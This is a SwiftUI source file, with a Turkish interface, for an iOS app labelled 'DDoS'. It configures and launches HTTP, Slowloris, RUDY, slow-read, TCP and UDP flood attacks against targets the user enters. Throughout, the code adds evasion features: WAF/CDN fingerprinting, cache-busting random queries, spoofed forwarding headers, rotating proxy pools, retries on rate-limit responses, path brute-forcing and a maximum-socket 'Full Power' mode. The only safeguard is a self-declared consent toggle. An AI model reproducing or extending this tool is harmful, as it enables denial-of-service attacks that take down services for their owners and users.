import SwiftUI
import Charts
import UIKit

struct ProxDDoSView: View {
    @StateObject private var store = ProxyStore()
    @StateObject private var engine = DDoSEngine()
    @StateObject private var nwEngine = NWHTTPFloodEngine()

    @State private var mode: AttackMode = .httpFlood
    @State private var target = "https://"
    @State private var method = "GET"
    @State private var profile: AttackProfile = .browser
    @State private var headersText = ""
    @State private var bodyText = ""
    @State private var concurrency: Double = 64
    @State private var duration: Double = 60
    @State private var warmupSeconds: Double = 10
    @State private var randomizePath = true
    @State private var adaptive = true
    @State private var skipBody = true
    @State private var rateLimitOn = false
    @State private var rateLimitRPS: Double = 500
    @State private var autoStopOn = false
    @State private var autoStopFailures: Double = 100
    @State private var autoRecoveryOn = false
    @State private var methodRotation = false
    @State private var headerRealism = true
    @State private var retryMax: Double = 2
    @State private var wordlistText = ""
    @State private var slowCount: Double = 200
    @State private var slowKeepAlive: Double = 10
    @State private var tcpPort: Double = 80
    @State private var tcpPayloadSize: Double = 64
    @State private var udpPort: Double = 53
    @State private var udpPayloadSize: Double = 512
    @State private var udpPPS: Double = 0
    @State private var showProxy = false
    @State private var showHealth = false
    @State private var showLogs = false
    @State private var showChart = true
    @State private var shareURL: URL?
    @State private var err: String?
    @State private var preflight: PreflightInfo?
    @State private var preflighting = false
    @State private var discovering = false
    @State private var consent = false
    @State private var presets: [AttackPreset] = PresetStore.load()
    @State private var presetName = ""
    @State private var nwFullPower = false

    private let methods = ["GET", "POST", "PUT", "DELETE", "HEAD", "PATCH", "OPTIONS"]

    var body: some View {
        NavigationStack {
            Form {
                fullPowerSection
                modeSection
                targetSection
                if !nwFullPower {
                    if mode.needsProxy { preflightSection }
                    if mode == .httpFlood {
                        profileSection
                        headerSection
                    }
                    paramsSection
                    if mode == .httpFlood {
                        advancedSection
                    } else if mode == .slowloris || mode == .rudy || mode == .slowRead {
                        slowSection
                    } else if mode == .tcpFlood {
                        tcpSection
                    } else if mode == .udpFlood {
                        udpSection
                    }
                    presetSection
                    if mode.needsProxy { proxySection }
                }
                if nwFullPower {
                    nwLiveSection
                    if showChart { nwChartSection }
                    nwLogSection
                } else {
                    liveSection
                    if showChart { chartSection }
                    if showLogs { logSection }
                }
                consentSection
                actionSection
            }
            .navigationTitle("DDoS")
            .toolbar {
                ToolbarItemGroup(placement: .topBarTrailing) {
                    Button { showChart.toggle() } label: {
                        Image(systemName: "chart.xyaxis.line")
                    }
                    Button { showHealth = true } label: {
                        Image(systemName: "chart.bar.xaxis")
                    }
                    Button { showLogs.toggle(); engine.setPublishLogs(showLogs) } label: {
                        Image(systemName: showLogs
                              ? "list.bullet.rectangle.fill"
                              : "list.bullet.rectangle")
                    }
                }
            }
            .sheet(isPresented: $showProxy) { ProxyEditorView(store: store) }
            .sheet(isPresented: $showHealth) { HealthView(store: store) }
            .sheet(item: Binding(get: { shareURL.map { ShareItem(url: $0) } },
                                 set: { if $0 == nil { shareURL = nil } })) { item in
                DDoSShareSheet(url: item.url)
            }
            .alert("Hata", isPresented: Binding(get: { err != nil },
                                                set: { if !$0 { err = nil } })) {
                Button("Tamam", role: .cancel) {}
            } message: { Text(err ?? "") }
            .onAppear {
                engine.attach(store: store)
                engine.setPublishLogs(showLogs)
                if headersText.isEmpty { headersText = headersString(profile.headers()) }
            }
            .onDisappear {
                engine.setPublishLogs(false)
                if nwEngine.running { nwEngine.stop() }
            }
            .onChange(of: profile) { _, newValue in
                if newValue != .custom { headersText = headersString(newValue.headers()) }
            }
        }
    }

    // MARK: - Tam Güç bölümü

    @ViewBuilder private var fullPowerSection: some View {
        Section {
            if nwEngine.running {
                HStack {
                    ProgressView().scaleEffect(0.7)
                    VStack(alignment: .leading, spacing: 2) {
                        Text("Tam güç çalışıyor").font(.subheadline.bold())
                        Text(DeviceCapability.summary)
                            .font(.caption2).foregroundStyle(.secondary)
                    }
                    Spacer()
                    Button("Durdur", role: .destructive) { nwEngine.stop() }
                }
            } else {
                Button {
                    startFullPower()
                } label: {
                    HStack {
                        Image(systemName: "bolt.fill")
                        Text("⚡ Tam Güç (Oto)")
                            .bold()
                        Spacer()
                        Text("\(DeviceCapability.maxNWSockets) paralel")
                            .font(.caption).foregroundStyle(.white.opacity(0.8))
                    }
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 6)
                }
                .buttonStyle(.borderedProminent)
                .tint(.orange)
                .disabled(!consent || nwEngine.running || engine.running)
                Text(DeviceCapability.summary)
                    .font(.caption2).foregroundStyle(.secondary)
            }
            Toggle("Tam güç modu (NWConnection)", isOn: $nwFullPower)
                .disabled(nwEngine.running || engine.running)
        } header: {
            Text("Hızlı")
        }
    }

    // MARK: - Mevcut bölümler (URLSession modu)

    @ViewBuilder private var modeSection: some View {
        if !nwFullPower {
            Section("Mod") {
                Picker("Mod", selection: $mode) {
                    ForEach(AttackMode.allCases) { Text($0.rawValue).tag($0) }
                }.pickerStyle(.menu)
            }
        }
    }

    @ViewBuilder private var targetSection: some View {
        Section("Hedef") {
            TextField(nwFullPower
                      ? "https://ornek.com"
                      : (mode.needsURLParsing
                         ? "https://ornek.com — virgülle çoklu"
                         : "ornek.com"),
                      text: $target, axis: .vertical)
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
                .keyboardType(.URL)
                .lineLimit(1...4)
            if !nwFullPower && mode == .httpFlood {
                Picker("Method", selection: $method) {
                    ForEach(methods, id: \.self) { Text($0) }
                }
            }
        }
    }

    @ViewBuilder private var preflightSection: some View {
        Section("Analiz") {
            Button {
                runPreflight()
            } label: {
                HStack {
                    if preflighting { ProgressView().controlSize(.small) }
                    Text(preflighting ? "Analiz ediliyor..." : "Hedefi analiz et (WAF/CDN)")
                    Spacer()
                    if let p = preflight {
                        Text(p.cdn ?? (p.status.map { "HTTP \($0)" } ?? "-"))
                            .foregroundStyle(.secondary)
                    }
                }
            }
            .disabled(preflighting)
            if let p = preflight {
                VStack(alignment: .leading, spacing: 4) {
                    if let e = p.error { Text(e).font(.caption2).foregroundStyle(.red) }
                    if let s = p.server { Text("Server: \(s)").font(.caption2) }
                    if let c = p.cdn { Text("CDN/WAF: \(c)").font(.caption2).foregroundStyle(.orange) }
                    Text("Toplam: \(p.totalMs) ms").font(.caption2).foregroundStyle(.secondary)
                }
            }
        }
    }

    @ViewBuilder private var profileSection: some View {
        Section("Profil") {
            Picker("Profil", selection: $profile) {
                ForEach(AttackProfile.allCases) { Text($0.rawValue).tag($0) }
            }
        }
    }

    @ViewBuilder private var headerSection: some View {
        Section("Header / Body") {
            TextEditor(text: $headersText)
                .frame(minHeight: 110)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            TextEditor(text: $bodyText)
                .frame(minHeight: 60)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            Text("Body yalnızca GET/HEAD dışı methodlarda gönderilir.")
                .font(.caption2).foregroundStyle(.secondary)
        }
    }

    @ViewBuilder private var paramsSection: some View {
        Section("Parametreler") {
            if mode == .httpFlood || mode == .tcpFlood || mode == .udpFlood {
                HStack { Text("Eşzamanlılık"); Spacer(); Text("\(Int(concurrency))").monospacedDigit() }
                Slider(value: $concurrency, in: 1...Double(DeviceCapability.maxURLSessionTasks), step: 1)
                Text("URLSession gerçek limiti 6/host; fazlası kuyruğa girer. Gerçek paralellik için Tam Güç kullan.")
                    .font(.caption2).foregroundStyle(.orange)
            }
            HStack { Text("Süre"); Spacer(); Text("\(Int(duration)) sn").monospacedDigit() }
            Slider(value: $duration, in: 5...600, step: 5)
            if mode == .httpFlood {
                HStack { Text("Warmup"); Spacer(); Text("\(Int(warmupSeconds)) sn").monospacedDigit() }
                Slider(value: $warmupSeconds, in: 0...60, step: 1)
            }
        }
    }

    @ViewBuilder private var advancedSection: some View {
        Section("Gelişmiş") {
            Toggle("Adaptif eşzamanlılık (AIMD)", isOn: $adaptive)
            Toggle("Yanıt gövdesini atla (sadece header)", isOn: $skipBody)
            Toggle("Cache bypass (rastgele query)", isOn: $randomizePath)
            Toggle("Method rotasyonu", isOn: $methodRotation)
            Toggle("Header realizmi (XFF/CH/Sec-Fetch/Referer)", isOn: $headerRealism)
            HStack { Text("Retry (429/503)"); Spacer(); Text("\(Int(retryMax))").monospacedDigit() }
            Slider(value: $retryMax, in: 0...5, step: 1)
            Toggle("Rate limit", isOn: $rateLimitOn)
            if rateLimitOn {
                HStack { Text("RPS"); Spacer(); Text("\(Int(rateLimitRPS))").monospacedDigit() }
                Slider(value: $rateLimitRPS, in: 10...10000, step: 10)
            }
            Toggle("Auto-stop (ardışık hata)", isOn: $autoStopOn)
            if autoStopOn {
                HStack { Text("Eşik"); Spacer(); Text("\(Int(autoStopFailures))").monospacedDigit() }
                Slider(value: $autoStopFailures, in: 10...2000, step: 10)
            }
            Toggle("Auto-recovery durdur (hedef toparlanınca)", isOn: $autoRecoveryOn)
            VStack(alignment: .leading, spacing: 4) {
                Text("Path wordlist (satır satır)").font(.caption)
                TextEditor(text: $wordlistText)
                    .frame(minHeight: 60)
                    .font(.system(.footnote, design: .monospaced))
                    .textInputAutocapitalization(.never)
                    .autocorrectionDisabled()
                Button {
                    runDiscovery()
                } label: {
                    HStack {
                        if discovering { ProgressView().controlSize(.small) }
                        Text(discovering ? "Deneniyor..." : "Kelimeleri dene (200/301 bul)")
                    }
                }
                .disabled(discovering || wordlistText.isEmpty)
            }
        }
    }

    @ViewBuilder private var slowSection: some View {
        Section(mode.rawValue) {
            HStack { Text("Bağlantı sayısı"); Spacer(); Text("\(Int(slowCount))").monospacedDigit() }
            Slider(value: $slowCount, in: 10...2000, step: 10)
            HStack { Text("Keep-alive"); Spacer(); Text("\(Int(slowKeepAlive)) sn").monospacedDigit() }
            Slider(value: $slowKeepAlive, in: 2...60, step: 1)
        }
    }

    @ViewBuilder private var tcpSection: some View {
        Section("TCP Flood") {
            HStack { Text("Port"); Spacer(); Text("\(Int(tcpPort))").monospacedDigit() }
            Slider(value: $tcpPort, in: 1...65535, step: 1)
            HStack { Text("Payload boyutu (byte)"); Spacer(); Text("\(Int(tcpPayloadSize))").monospacedDigit() }
            Slider(value: $tcpPayloadSize, in: 1...65535, step: 1)
        }
    }

    @ViewBuilder private var udpSection: some View {
        Section("UDP Flood") {
            HStack { Text("Port"); Spacer(); Text("\(Int(udpPort))").monospacedDigit() }
            Slider(value: $udpPort, in: 1...65535, step: 1)
            HStack { Text("Payload boyutu (byte)"); Spacer(); Text("\(Int(udpPayloadSize))").monospacedDigit() }
            Slider(value: $udpPayloadSize, in: 1...65000, step: 1)
            HStack { Text("PPS (0 = sınırsız)"); Spacer(); Text("\(Int(udpPPS))").monospacedDigit() }
            Slider(value: $udpPPS, in: 0...50000, step: 100)
        }
    }

    @ViewBuilder private var presetSection: some View {
        Section("Presetler") {
            if !presets.isEmpty {
                ForEach(presets) { p in
                    HStack {
                        Button { load(p) } label: {
                            VStack(alignment: .leading, spacing: 2) {
                                Text(p.name).font(.subheadline)
                                Text("\(p.mode) · \(p.method) · \(Int(p.concurrency))x\(Int(p.duration))s")
                                    .font(.caption2).foregroundStyle(.secondary)
                            }
                        }
                        Spacer()
                        Button(role: .destructive) {
                            remove(p)
                        } label: { Image(systemName: "trash") }
                    }
                }
            }
            HStack {
                TextField("Preset adı", text: $presetName)
                Button("Kaydet") { savePreset() }
                    .disabled(presetName.trimmingCharacters(in: .whitespaces).isEmpty)
            }
        }
    }

    @ViewBuilder private var proxySection: some View {
        Section {
            Button { showProxy = true } label: {
                HStack {
                    Text("Proxy Havuzu")
                    Spacer()
                    Text(proxySubtitle).foregroundStyle(.secondary)
                }
            }
            if store.socksAuthWarnings > 0 {
                Text("\(store.socksAuthWarnings) SOCKS5 auth proxy atlandı.")
                    .font(.caption2).foregroundStyle(.orange)
            }
            if store.count < 32 {
                Text("Proxy az (\(store.count)); URLSession modunda gerçek paralellik düşük kalır. Tam Güç için proxy gerekmez.")
                    .font(.caption2).foregroundStyle(.orange)
            }
        }
    }

    private var proxySubtitle: String {
        var parts = ["\(store.count) adet"]
        if store.cooldownCount > 0 { parts.append("\(store.cooldownCount) soğumada") }
        return parts.joined(separator: " · ")
    }

    // MARK: - NW Tam Güç canlı

    @ViewBuilder private var nwLiveSection: some View {
        Section("Canlı (Tam Güç)") {
            row("Gönderilen", "\(nwEngine.stats.sent)")
            row("Başarılı", "\(nwEngine.stats.success)")
            row("Başarısız", "\(nwEngine.stats.failed)")
            row("Bayt", ByteCountFormatter.string(fromByteCount: Int64(nwEngine.stats.bytes),
                                                  countStyle: .binary))
            row("RPS", String(format: "%.1f", nwEngine.stats.rps))
            row("Aktif bağlantı", "\(nwEngine.stats.activeConnections)")
        }
    }

    @ViewBuilder private var nwChartSection: some View {
        Section("Grafik") {
            if nwEngine.series.isEmpty {
                Text("Veri bekleniyor...").font(.caption).foregroundStyle(.secondary)
            } else {
                Chart {
                    ForEach(Array(nwEngine.series.enumerated()), id: \.offset) { i, p in
                        LineMark(x: .value("t", i), y: .value("RPS", p.1))
                            .foregroundStyle(.green)
                    }
                }
                .frame(height: 90)
                Chart {
                    ForEach(Array(nwEngine.series.enumerated()), id: \.offset) { i, p in
                        LineMark(x: .value("t", i), y: .value("Err", p.2 * 100))
                            .foregroundStyle(.red)
                    }
                }
                .frame(height: 50)
            }
        }
    }

    @ViewBuilder private var nwLogSection: some View {
        Section {
            if nwEngine.logs.isEmpty {
                Text("Henüz kayıt yok.").font(.caption).foregroundStyle(.secondary)
            } else {
                ForEach(nwEngine.logs.suffix(40).reversed()) { e in
                    HStack(alignment: .top, spacing: 8) {
                        Circle().fill(e.error == nil ? Color.green : Color.red)
                            .frame(width: 6, height: 6).padding(.top, 6)
                        VStack(alignment: .leading, spacing: 2) {
                            Text("\(e.method) \(e.path)")
                                .font(.system(.caption, design: .monospaced)).lineLimit(1)
                            Text("\(e.status) · \(e.ms)ms · \(e.bytes)B\(e.error.map { " · \($0)" } ?? "")")
                                .font(.system(.caption2, design: .monospaced))
                                .foregroundStyle(.secondary).lineLimit(1)
                        }
                    }
                }
            }
        } header: {
            HStack { Text("Log"); Spacer(); Text("\(nwEngine.logs.count)").font(.caption2) }
        }
    }

    // MARK: - URLSession canlı / chart / log

    @ViewBuilder private var liveSection: some View {
        Section("Canlı") {
            if engine.warmupPhase { Text("Warmup...").font(.caption2).foregroundStyle(.orange) }
            row("Gönderilen", "\(engine.stats.sent)")
            row("Başarılı", "\(engine.stats.success)")
            row("Başarısız", "\(engine.stats.failed)")
            row("Bayt", ByteCountFormatter.string(fromByteCount: Int64(engine.stats.bytes),
                                                  countStyle: .binary))
            row("RPS", String(format: "%.1f", engine.stats.rps))
            row("Eşzamanlılık", "\(engine.stats.currentConcurrency)")
            row("p50 / p95 / p99", "\(engine.stats.p50) / \(engine.stats.p95) / \(engine.stats.p99) ms")
            if !engine.errors.isEmpty {
                let list = engine.errors.map { "\($0.key.rawValue): \($0.value)" }
                    .sorted().joined(separator: "  ")
                Text(list).font(.caption2).foregroundStyle(.secondary)
            }
        }
    }

    @ViewBuilder private var chartSection: some View {
        Section("Grafik") {
            if engine.series.isEmpty {
                Text("Veri bekleniyor...").font(.caption).foregroundStyle(.secondary)
            } else {
                Chart {
                    ForEach(Array(engine.series.enumerated()), id: \.offset) { i, p in
                        LineMark(x: .value("t", i), y: .value("RPS", p.1))
                            .foregroundStyle(.green)
                    }
                }
                .frame(height: 90)
                Chart {
                    ForEach(Array(engine.series.enumerated()), id: \.offset) { i, p in
                        LineMark(x: .value("t", i), y: .value("Err", p.2 * 100))
                            .foregroundStyle(.red)
                    }
                }
                .frame(height: 50)
            }
        }
    }

    @ViewBuilder private var logSection: some View {
        Section {
            if engine.logs.isEmpty {
                Text("Henüz kayıt yok.").font(.caption).foregroundStyle(.secondary)
            } else {
                ForEach(engine.logs.suffix(60).reversed()) { e in logRow(e) }
            }
            Button(role: .destructive) {
                engine.clearLogs()
            } label: { Text("Logları temizle").frame(maxWidth: .infinity) }
        } header: {
            HStack { Text("Log"); Spacer(); Text("\(engine.logs.count)").font(.caption2) }
        }
    }

    private func logRow(_ e: LogEntry) -> some View {
        HStack(alignment: .top, spacing: 8) {
            Circle().fill(e.error == nil ? Color.green : Color.red)
                .frame(width: 6, height: 6).padding(.top, 6)
            VStack(alignment: .leading, spacing: 2) {
                Text("\(e.method) \(e.path)")
                    .font(.system(.caption, design: .monospaced)).lineLimit(1)
                Text("\(e.proxy) · \(e.status) · \(e.ms)ms · \(e.bytes)B\(e.httpVersion.map { " · \($0)" } ?? "")\(e.error.map { " · \($0)" } ?? "")")
                    .font(.system(.caption2, design: .monospaced))
                    .foregroundStyle(.secondary).lineLimit(1)
            }
        }
    }

    @ViewBuilder private var consentSection: some View {
        Section {
            Toggle(isOn: $consent) {
                Text("Hedefin sahibi olduğumu veya yazılı izin aldığımı onaylıyorum.")
                    .font(.caption)
            }
        }
    }

    @ViewBuilder private var actionSection: some View {
        Section {
            if nwEngine.running {
                Button(role: .destructive) { nwEngine.stop() } label: {
                    Text("Durdur (Tam Güç)").frame(maxWidth: .infinity)
                }
            } else if engine.running {
                Button(role: .destructive) { engine.stop() } label: {
                    Text("Durdur").frame(maxWidth: .infinity)
                }
            } else if nwFullPower {
                Button { startFullPower() } label: {
                    Text("Başlat (Tam Güç)").frame(maxWidth: .infinity)
                }
                .disabled(!consent)
            } else {
                Button { start() } label: {
                    Text("Başlat").frame(maxWidth: .infinity)
                }
                .disabled(!consent)
            }
            if !engine.running, !nwEngine.running, engine.stats.sent > 0 {
                Button("Raporu paylaş") {
                    if let data = engine.makeReport() {
                        let url = FileManager.default.temporaryDirectory
                            .appendingPathComponent("ddos-report.json")
                        try? data.write(to: url)
                        shareURL = url
                    }
                }
                .frame(maxWidth: .infinity)
            }
        }
    }

    private func row(_ k: String, _ v: String) -> some View {
        HStack { Text(k); Spacer(); Text(v).monospacedDigit() }
    }

    // MARK: - Tam Güç başlat

    private func startFullPower() {
        let raw = target.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !raw.isEmpty else { err = "Hedef gir."; return }
        let withScheme = raw.contains("://") ? raw : "https://\(raw)"
        guard let url = URL(string: withScheme),
              let host = url.host, !host.isEmpty else {
            err = "Geçersiz URL: \(raw)"; return
        }
        guard let cfg = AutoPreset.fullPower(for: url, duration: duration) else {
            err = "Konfigürasyon oluşturulamadı."; return
        }
        err = nil
        nwEngine.start(config: cfg)
    }

    // MARK: - URLSession başlat (mevcut davranış, proxy)

    private func runPreflight() {
        guard let first = target.split(separator: ",").first,
              let url = URL(string: first.trimmingCharacters(in: .whitespaces)),
              url.host != nil else {
            err = "Önce geçerli bir URL gir."; return
        }
        preflighting = true
        preflight = nil
        Task {
            let info = await Preflight.analyze(url: url)
            await MainActor.run {
                preflight = info
                preflighting = false
            }
        }
    }

    private func runDiscovery() {
        let parts = target.split(whereSeparator: { $0 == "," || $0 == "\n" })
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty }
        guard let first = parts.first else { err = "Hedef gir."; return }
        let raw = mode.needsProxy ? first : "http://\(first)"
        guard let url = URL(string: raw), url.host != nil else { err = "Geçersiz URL"; return }
        let words = wordlistText.split(whereSeparator: { $0 == "\n" || $0 == "\r" })
            .map { String($0).trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty }
        guard !words.isEmpty else { return }
        discovering = true
        Task {
            let hits = await PathDiscovery.discover(base: url, wordlist: words)
            await MainActor.run {
                discovering = false
                if hits.isEmpty { err = "Geçerli path bulunamadı." }
                else { wordlistText = hits.joined(separator: "\n") }
            }
        }
    }

    private func start() {
        let parts = target.split(whereSeparator: { $0 == "," || $0 == "\n" })
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty }
        var urls: [URL] = []
        for p in parts {
            let raw = mode.needsURLParsing ? p : "http://\(p)"
            let withScheme = raw.contains("://") ? raw : "http://\(raw)"
            guard let comps = URLComponents(string: withScheme),
                  let scheme = comps.scheme?.lowercased(),
                  scheme == "http" || scheme == "https",
                  let host = comps.host, !host.isEmpty,
                  let url = comps.url else {
                err = "Geçersiz URL: \(p)"; return
            }
            urls.append(url)
        }
        guard !urls.isEmpty else { err = "Hedef gir."; return }

        let rotate = methodRotation ? methods : []
        let opts = DDoSEngine.Options(
            mode: mode, targets: urls, method: method,
            headers: parseHeaders(headersText),
            body: bodyText.isEmpty ? nil : bodyText.data(using: .utf8),
            concurrency: Int(concurrency), duration: duration,
            warmupSeconds: mode == .httpFlood ? warmupSeconds : 0,
            randomizePath: randomizePath, adaptiveConcurrency: adaptive,
            rateLimitRPS: rateLimitOn ? rateLimitRPS : 0,
            autoStopAfterFailures: autoStopOn ? Int(autoStopFailures) : 0,
            autoRecovery: autoRecoveryOn, rotateMethods: rotate,
            randomizeHeaderValues: headerRealism, skipBody: skipBody,
            retryMax: Int(retryMax),
            pathWordlist: wordlistText.split(whereSeparator: { $0 == "\n" || $0 == "\r" })
                .map { String($0).trimmingCharacters(in: .whitespaces) }
                .filter { !$0.isEmpty },
            slowlorisCount: Int(slowCount), slowlorisKeepAlive: slowKeepAlive,
            tcpPort: UInt16(clamping: Int(tcpPort)),
            tcpPayloadSize: Int(tcpPayloadSize),
            udpPort: UInt16(clamping: Int(udpPort)),
            udpPayloadSize: Int(udpPayloadSize), udpPPS: udpPPS)
        engine.start(options: opts)
    }

    private func savePreset() {
        let trimmed = presetName.trimmingCharacters(in: .whitespaces)
        guard !trimmed.isEmpty else { return }
        let p = AttackPreset(
            name: trimmed, mode: mode.rawValue, target: target, method: method,
            profile: profile.rawValue, headersText: headersText, bodyText: bodyText,
            concurrency: concurrency, duration: duration, warmupSeconds: warmupSeconds,
            randomizePath: randomizePath, adaptive: adaptive, skipBody: skipBody,
            rateLimitOn: rateLimitOn, rateLimitRPS: rateLimitRPS,
            autoStopOn: autoStopOn, autoStopFailures: autoStopFailures,
            methodRotation: methodRotation, headerRealism: headerRealism,
            retryMax: retryMax, wordlist: wordlistText,
            slowCount: slowCount, slowKeepAlive: slowKeepAlive,
            autoRecoveryOn: autoRecoveryOn,
            tcpPort: tcpPort, tcpPayloadSize: tcpPayloadSize,
            udpPort: udpPort, udpPayloadSize: udpPayloadSize, udpPPS: udpPPS)
        presets.append(p)
        PresetStore.save(presets)
        presetName = ""
    }

    private func load(_ p: AttackPreset) {
        mode = AttackMode(rawValue: p.mode) ?? .httpFlood
        target = p.target
        method = p.method
        profile = AttackProfile(rawValue: p.profile) ?? .browser
        headersText = p.headersText
        bodyText = p.bodyText
        concurrency = p.concurrency
        duration = p.duration
        warmupSeconds = p.warmupSeconds
        randomizePath = p.randomizePath
        adaptive = p.adaptive
        skipBody = p.skipBody
        rateLimitOn = p.rateLimitOn
        rateLimitRPS = p.rateLimitRPS
        autoStopOn = p.autoStopOn
        autoStopFailures = p.autoStopFailures
        methodRotation = p.methodRotation
        headerRealism = p.headerRealism
        retryMax = p.retryMax
        wordlistText = p.wordlist
        slowCount = p.slowCount
        slowKeepAlive = p.slowKeepAlive
        autoRecoveryOn = p.autoRecoveryOn
        tcpPort = p.tcpPort ?? 80
        tcpPayloadSize = p.tcpPayloadSize ?? 64
        udpPort = p.udpPort ?? 53
        udpPayloadSize = p.udpPayloadSize ?? 512
        udpPPS = p.udpPPS ?? 0
    }

    private func remove(_ p: AttackPreset) {
        presets.removeAll { $0.id == p.id }
        PresetStore.save(presets)
    }

    private func headersString(_ h: [String: String]) -> String {
        h.map { "\($0.key): \($0.value)" }.sorted().joined(separator: "\n")
    }

    private func parseHeaders(_ text: String) -> [String: String] {
        var out: [String: String] = [:]
        for line in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" }) {
            guard let c = line.firstIndex(of: ":") else { continue }
            let k = line[line.startIndex..<c].trimmingCharacters(in: .whitespaces)
            let v = line[line.index(after: c)...].trimmingCharacters(in: .whitespaces)
            if k.isEmpty { continue }
            if v.lowercased() == "auto" { continue }
            out[k] = v
        }
        return out
    }
}

private struct ShareItem: Identifiable {
    let id = UUID()
    let url: URL
}

struct DDoSShareSheet: UIViewControllerRepresentable {
    let url: URL
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: [url], applicationActivities: nil)
    }
    func updateUIViewController(_ uiViewController: UIActivityViewController, context: Context) {}
}

struct ProxyEditorView: View {
    @ObservedObject var store: ProxyStore
    @Environment(\.dismiss) private var dismiss
    @State private var text = ""

    var body: some View {
        NavigationStack {
            VStack(spacing: 0) {
                TextEditor(text: $text)
                    .font(.system(.footnote, design: .monospaced))
                    .textInputAutocapitalization(.never)
                    .autocorrectionDisabled()
                    .padding(8)
                Divider()
                HStack {
                    Text("\(store.count) geçerli").font(.caption).foregroundStyle(.secondary)
                    Spacer()
                    Button("Temizle") { text = ""; store.clear() }.foregroundStyle(.red)
                    Button("Kaydet") {
                        store.rawText = text; store.reload(); dismiss()
                    }.buttonStyle(.borderedProminent)
                }.padding()
            }
            .navigationTitle("Proxy Listesi")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Kapat") { dismiss() }
                }
            }
            .onAppear { text = store.rawText }
        }
    }
}

struct HealthView: View {
    @ObservedObject var store: ProxyStore
    @Environment(\.dismiss) private var dismiss

    var body: some View {
        NavigationStack {
            List {
                ForEach(store.healthList, id: \.0.id) { (p, h) in
                    VStack(alignment: .leading, spacing: 4) {
                        HStack {
                            Text(p.maskedDisplay).font(.system(.caption, design: .monospaced))
                                .lineLimit(1)
                            Spacer()
                            Text(String(format: "%.0f%%", h.okEWMA * 100))
                                .font(.caption).foregroundStyle(h.okEWMA > 0.5 ? .green : .red)
                        }
                        Text("deneme: \(h.attempts) · başarı: \(h.successes) · lat: \(Int(h.latEWMA))ms · skor: \(String(format: "%.2f", h.score)) · uçuşta: \(h.inFlight)")
                            .font(.caption2).foregroundStyle(.secondary)
                        if h.cooldownUntil > Date() {
                            Text("soğumada").font(.caption2).foregroundStyle(.orange)
                        }
                    }
                }
            }
            .navigationTitle("Proxy Sağlık")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Kapat") { dismiss() }
                }
                ToolbarItem(placement: .topBarTrailing) {
                    Button { store.refresh() } label: {
                        Image(systemName: "arrow.clockwise")
                    }
                }
            }
            .onAppear { store.refresh() }
        }
    }
}
